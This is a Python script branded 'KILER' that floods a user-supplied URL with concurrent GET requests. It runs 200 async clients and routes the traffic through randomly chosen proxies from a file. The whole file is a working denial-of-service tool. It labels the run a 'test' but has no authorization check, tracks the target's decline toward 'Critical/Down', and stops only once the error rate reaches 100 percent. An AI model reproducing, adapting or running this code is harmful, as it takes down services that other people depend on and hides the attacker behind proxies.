# pip install aiohttp

import asyncio
import aiohttp
import random
import time
import sys
from urllib.parse import urlparse

LOGO = r"""
KILER
"""

ERROR_THRESHOLD = 100
CLIENTS = 200
CONNECTIONS_PER_CLIENT = 3
MENU_INTERVAL = 2
REQUEST_TIMEOUT = 10

stats = {
    "active_requests": 0,
    "total": 0,
    "errors": 0,
    "success_times": []
}

STATUSES = [
    "Excellent", "Very good", "Good", "Fair",
    "Slowing", "Bad", "Very bad", "Critical/Down"
]

def clear():
    sys.stdout.write("\033[2J\033[H")
    sys.stdout.flush()

def status_by_error_rate(err):
    idx = min(int(err // (100 / len(STATUSES))), len(STATUSES) - 1)
    return STATUSES[idx]

def ensure_http_https(url: str):
    parsed = urlparse(url if "://" in url else "http://" + url)
    if parsed.scheme not in {"http", "https"}:
        raise ValueError("Only http and https are allowed.")

async def single_request(session, url, proxy_pool):
    t0 = time.time()
    stats["active_requests"] += 1
    proxy = random.choice(proxy_pool)
    try:
        async with session.get(url, proxy=proxy, timeout=REQUEST_TIMEOUT) as r:
            await r.content.read(64)
            elapsed = time.time() - t0
            if r.status == 200:
                stats["success_times"].append(elapsed)
            else:
                stats["errors"] += 1
    except Exception:
        stats["errors"] += 1
    finally:
        stats["total"] += 1
        stats["active_requests"] -= 1

async def client_task(url, stop_event, proxy_pool):
    timeout = aiohttp.ClientTimeout(total=None, sock_connect=REQUEST_TIMEOUT, sock_read=REQUEST_TIMEOUT)
    async with aiohttp.ClientSession(timeout=timeout) as session:
        while not stop_event.is_set():
            await asyncio.gather(
                *[single_request(session, url, proxy_pool) for _ in range(CONNECTIONS_PER_CLIENT)]
            )
            await asyncio.sleep(0.05)

async def menu_task(start_time, stop_event, proxy_pool):
    while not stop_event.is_set():
        await asyncio.sleep(MENU_INTERVAL)
        clear()
        print(LOGO)
        total = stats["total"]
        errors = stats["errors"]
        avg_time = (sum(stats["success_times"]) / len(stats["success_times"])) if stats["success_times"] else 0.0
        error_rate = (errors / total * 100.0) if total else 0.0
        rps = (total / max(1e-6, (time.time() - start_time)))
        print(f"Server status: {status_by_error_rate(error_rate)}")
        print(f"Requests/sec: {rps:.2f}")
        print(f"Avg response time: {avg_time:.2f}s")
        print(f"Error rate: {error_rate:.2f}%")
        print(f"Active requests: {stats['active_requests']}")
        print(f"Proxies loaded: {len(proxy_pool)}")

        if total >= 50 and error_rate >= ERROR_THRESHOLD:
            print("\n[✓] Error threshold reached. Stopping test.")
            stop_event.set()

async def start():
    clear()
    print(LOGO)
    url = input("Enter URL (http or https): ").strip()
    if "://" not in url:
        url = "http://" + url
    ensure_http_https(url)

    try:
        with open("proxies_alive.txt", "r") as f:
            proxy_pool = [line.strip() for line in f if line.strip()]
    except FileNotFoundError:
        print("File 'proxies_alive.txt' not found!")
        return

    if not proxy_pool:
        print("No proxies found in 'proxies_alive.txt'!")
        return

    stop_event = asyncio.Event()
    start_time = time.time()

    asyncio.create_task(menu_task(start_time, stop_event, proxy_pool))
    for _ in range(CLIENTS):
        asyncio.create_task(client_task(url, stop_event, proxy_pool))

    await stop_event.wait()
    print("\nTest finished.")

if __name__ == "__main__":
    try:
        asyncio.run(start())
    except ValueError as e:
        print(f"\nError: {e}")
